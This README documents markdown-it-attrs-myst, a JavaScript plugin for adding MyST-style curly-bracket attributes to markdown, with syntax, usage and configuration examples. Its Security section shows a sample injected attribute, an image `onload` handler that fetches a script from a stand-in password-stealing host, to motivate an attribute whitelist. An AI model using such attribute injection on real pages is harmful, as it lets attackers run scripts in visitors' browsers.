# markdown-it-attrs-myst <!-- omit in toc -->

Add classes, identifiers and attributes to your markdown with `{}` curly brackets, the way [MyST](https://mystmd.org/) does:
on the line before a block, or directly after an inline element.

```md
{.note #intro}
A paragraph with a class and an identifier.

An image with a class: ![](board.png){.framed}, and *emphasis*{.red}.
```

```html
<p class="note" id="intro">A paragraph with a class and an identifier.</p>
<p>An image with a class: <img src="board.png" alt="" class="framed">, and <em class="red">emphasis</em>.</p>
```

This is a fork of [markdown-it-attrs](https://github.com/arve0/markdown-it-attrs) by Arve Seljebu,
following MyST's [block attributes](https://myst-parser.readthedocs.io/en/latest/syntax/optional.html#block-attributes)
(as in [djot](https://htmlpreview.github.io/?https://github.com/jgm/djot/blob/master/doc/syntax.html#block-attributes)),
which the Python [MyST-Parser](https://github.com/executablebooks/MyST-Parser) implements in [mdit-py-plugins](https://github.com/executablebooks/mdit-py-plugins),
instead of markdown-it-attrs' attributes at the end of a block (as in [pandoc](https://pandoc.org/MANUAL.html#extension-header_attributes)).
See [jupyter-book/mystmd#2934](https://github.com/jupyter-book/mystmd/issues/2934) for attributes in the JavaScript MyST tools.

# Table of contents <!-- omit in toc -->

- [Differences from markdown-it-attrs](#differences-from-markdown-it-attrs)
- [Syntax](#syntax)
- [Install](#install)
- [Usage](#usage)
- [Security](#security)
- [Error handling](#error-handling)
- [Limitations](#limitations)
- [Custom rendering](#custom-rendering)
- [Custom delimiters](#custom-delimiters)
- [Development](#development)
- [License](#license)

## Differences from markdown-it-attrs

- Block attributes go on the line before the block, alone on it.
  Like in MyST, they can't interrupt a paragraph, and stacked lines add up.
- Attributes at the end of a block are text: `# header {.style-me}` keeps its `{.style-me}`.
  So are the forms that came with them: on the last line of a list, after a horizontal rule, in table cells (with `colspan` and `rowspan`),
  and in the info string of a fenced code block, which MyST uses for directives (```` ```{note} ````).
- Attributes directly after an inline element work as in markdown-it-attrs.
- The attributes themselves are read as MyST reads them, in [inline options of roles and directives](https://mystmd.org/guide/inline-options) (`` {name .class}`content` ``),
  so there are no CSS modules (`..foo`), dots in classes (`.a.b`), or bare keys (`{name}`), which MyST reads as the name of a role or directive.

## Syntax

On the line before a block, attributes go to that block:

````md
{#intro .big}
## Heading

{.steps}
- one
- two

{data-file="index.js"}
```js
run();
```
````

Stacked lines add up, classes accumulating and lower attributes winning:

```md
{#a .x k=1}
{#b .y k=2}
A paragraph with the identifier b, classes x and y, and k=2.
```

Directly after an inline element, attributes go to that element:

```md
![](board.png){.framed}, `code`{.c}, [a link](https://example.com){target=_blank}, **bold**{.red}
```

Spans of text, `[a span]{.red}`, work with the [markdown-it-bracketed-spans](https://github.com/mb21/markdown-it-bracketed-spans) plugin, loaded as well.

Inside the brackets, separated by spaces:

- `.foo` is a class, of letters, digits, `_` and `-`; several of them are combined
- `#foo` is the identifier, of the same characters, not starting with a digit
- `key=value`, or `key="value with spaces"`, is any other attribute

## Install

From GitHub, at a tag or a commit (tags are `myst-v…`, since the plain `v…` ones are markdown-it-attrs' own):

```
$ npm install --save github:antmicro/markdown-it-attrs-myst#myst-v0.1.1
```

## Usage

```js
var md = require('markdown-it')();
var markdownItAttrs = require('markdown-it-attrs-myst');

md.use(markdownItAttrs, {
  // optional, these are default options
  leftDelimiter: '{',
  rightDelimiter: '}',
  allowedAttributes: []  // empty array = all attributes are allowed
});

var src = '{.green #id}\n# header\n\nsome text with *emphasis*{with=attrs and="attrs with space"}';
var res = md.render(src);

console.log(res);
```

## Security
A user may insert rogue attributes like this:
```js
![](img.png){onload=fetch('https://imstealingyourpasswords.com/script.js').then(...)}
```

If security is a concern, use an attribute whitelist:

```js
md.use(markdownItAttrs, {
  allowedAttributes: ['id', 'class', /^regex.*$/]
});
```

Now only `id`, `class` and attributes beginning with `regex` are allowed:

```md
{#red .green regex=allowed onclick=alert('hello')}
text
```

Output:
```html
<p id="red" class="green" regex="allowed">text</p>
```

## Error handling

By default, if a pattern transform throws an error, the error is logged with `console.error`
and rendering continues with a best-effort result. Pass `errorHandler` to change this behavior:

```js
md.use(markdownItAttrs, {
  errorHandler: (error, patternName) => {
    throw error;
  }
});
```

If it throws the error like above, the error propagates out of `md.render()` / `md.renderInline()`,
otherwise rendering continues as normal.

## Limitations
markdown-it-attrs-myst relies on markdown parsing in markdown-it, which means some
special cases are not possible to fix. Like using `_` outside and inside
attributes:

```md
_i want [all of this](/link){target="_blank"} to be italics_
```

Above example will render to:
```html
<p>_i want <a href="/link">all of this</a>{target=&quot;<em>blank&quot;} to be italics</em></p>
```

...which is probably not what you wanted. Of course, you could use `*` for
italics to solve this parsing issue:

```md
*i want [all of this](/link){target="_blank"} to be italics*
```

Output:
```html
<p><em>i want <a href="/link" target="_blank">all of this</a> to be italics</em></p>
```

In a tight list, markdown-it doesn't render the paragraphs of its items, so neither the attributes given to them.

## Custom rendering
By default, the attributes of a fenced code block are rendered on `<pre>`.

If you prefer markdown-it's default behavior (attributes on `<code>`), opt out:

```js
md.use(markdownItAttrs, {
  fenceAttrsOnPre: false
});
```

If you need fully custom output, define your own `fence` renderer, rendering the attributes with `slf.renderAttrs(token)`.
The plugin will not override an existing custom `fence` renderer.
Read more about [custom rendering at markdown-it](https://github.com/markdown-it/markdown-it/blob/master/docs/architecture.md#renderer).

## Custom delimiters

To use different delimiters than the default, add configuration for `leftDelimiter` and `rightDelimiter`:

```js
md.use(attrs, {
  leftDelimiter: '[',
  rightDelimiter: ']'
});
```

Which will render

```md
[.large]
# title
```

as

```html
<h1 class="large">title</h1>
```

## Development
Tests are in [test.js](./test.js).

Run all tests:
```sh
npm test
```

Run particular test:
```sh
npm test -- -g "not crash"
```

In tests, use helper function `replaceDelimiters` to make test run with
different delimiters (`{}`, `[]` and `[[]]`).

For easy access to HTML output you can use [debug.js](./debug.js):

```sh
node debug.js # will print HTML output
```

## License

MIT © [Arve Seljebu](http://arve0.github.io/), 2026 [Antmicro](https://antmicro.com)
